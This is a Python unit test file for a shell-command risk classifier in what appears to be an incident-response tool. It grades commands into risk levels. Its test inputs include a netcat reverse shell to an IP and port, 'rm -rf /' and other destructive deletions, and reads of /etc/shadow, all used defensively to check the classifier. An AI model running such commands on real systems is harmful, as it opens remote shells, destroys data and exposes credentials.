"""命令风险分类器单测。"""
from ir_client.core.risk import classify


def test_readonly():
    assert classify("ls -la /tmp")[0] == "L0"
    assert classify("cat /etc/passwd")[0] == "L0"
    assert classify("ps aux")[0] == "L0"
    assert classify("ss -tunap")[0] == "L0"
    assert classify("systemctl status sshd")[0] == "L0"
    assert classify("find /tmp -type f -name '*.sh'")[0] == "L0"
    assert classify("crontab -l")[0] == "L0"
    assert classify("ip addr show")[0] == "L0"
    assert classify("head -c 100 /etc/ld.so.preload")[0] == "L0"
    assert classify("stat /etc/rc.local")[0] == "L0"
    assert classify("df -h")[0] == "L0"


def test_l2_writes():
    assert classify("rm -rf /tmp/x")[0] == "L2"
    assert classify("kill -9 1234")[0] == "L2"
    assert classify("usermod -L bob")[0] == "L2"
    assert classify("iptables -I INPUT -s 1.2.3.4 -j DROP")[0] == "L2"
    assert classify("chmod 777 /tmp/x")[0] == "L2"
    assert classify("echo hacked > /etc/rc.local")[0] == "L2"


def test_parameter_upgrades():
    assert classify("find /tmp -delete")[0] == "L2"
    assert classify("find /tmp -type f -exec rm {} \\;")[0] == "L2"
    assert classify("crontab -r")[0] == "L2"
    assert classify("rpm -e evilpkg")[0] == "L2"


def test_pipeline_takes_max():
    assert classify("cat /etc/passwd | grep root")[0] == "L0"
    assert classify("cat /tmp/x | rm -rf /")[0] == "L2"
    assert classify("ls; kill -9 1")[0] == "L2"


def test_command_substitution():
    assert classify("cat $(which ls)")[0] == "L0"
    assert classify("cat $(rm -rf /tmp)")[0] == "L2"
    assert classify("echo `kill 1`")[0] == "L2"


def test_sudo_and_wrappers():
    assert classify("sudo cat /etc/shadow")[0] == "L0"
    assert classify("sudo rm /etc/passwd")[0] == "L2"
    assert classify("sudo sh -c 'cat /etc/shadow'")[0] == "L0"
    assert classify("sudo sh -c 'rm -rf /tmp/*'")[0] == "L2"
    assert classify("nohup cat /tmp/x")[0] == "L0"
    assert classify("timeout 10 ls")[0] == "L0"


def test_systemctl_l1():
    assert classify("systemctl stop evil")[0] == "L1"
    assert classify("systemctl disable --now evil")[0] == "L1"
    assert classify("systemctl list-timers --all")[0] == "L0"
    assert classify("systemctl is-active sshd")[0] == "L0"


def test_ip_config_write():
    assert classify("ip addr add 1.2.3.4/24 dev eth0")[0] == "L2"
    assert classify("ip link set eth0 down")[0] == "L2"
    assert classify("ip -br addr")[0] == "L0"


def test_failsafe_unknown():
    assert classify("someunknowncmd --flag")[0] == "L2"
    assert classify("python3 /tmp/evil.py")[0] == "L2"
    assert classify("nc -e /bin/sh 1.2.3.4 4444")[0] == "L2"


def test_quoted_pipe_is_single_command():
    # 引号内的 | 不拆管道
    assert classify("grep 'a|b' /etc/passwd")[0] == "L0"


def test_empty():
    assert classify("")[0] == "L0"
    assert classify("   ")[0] == "L0"
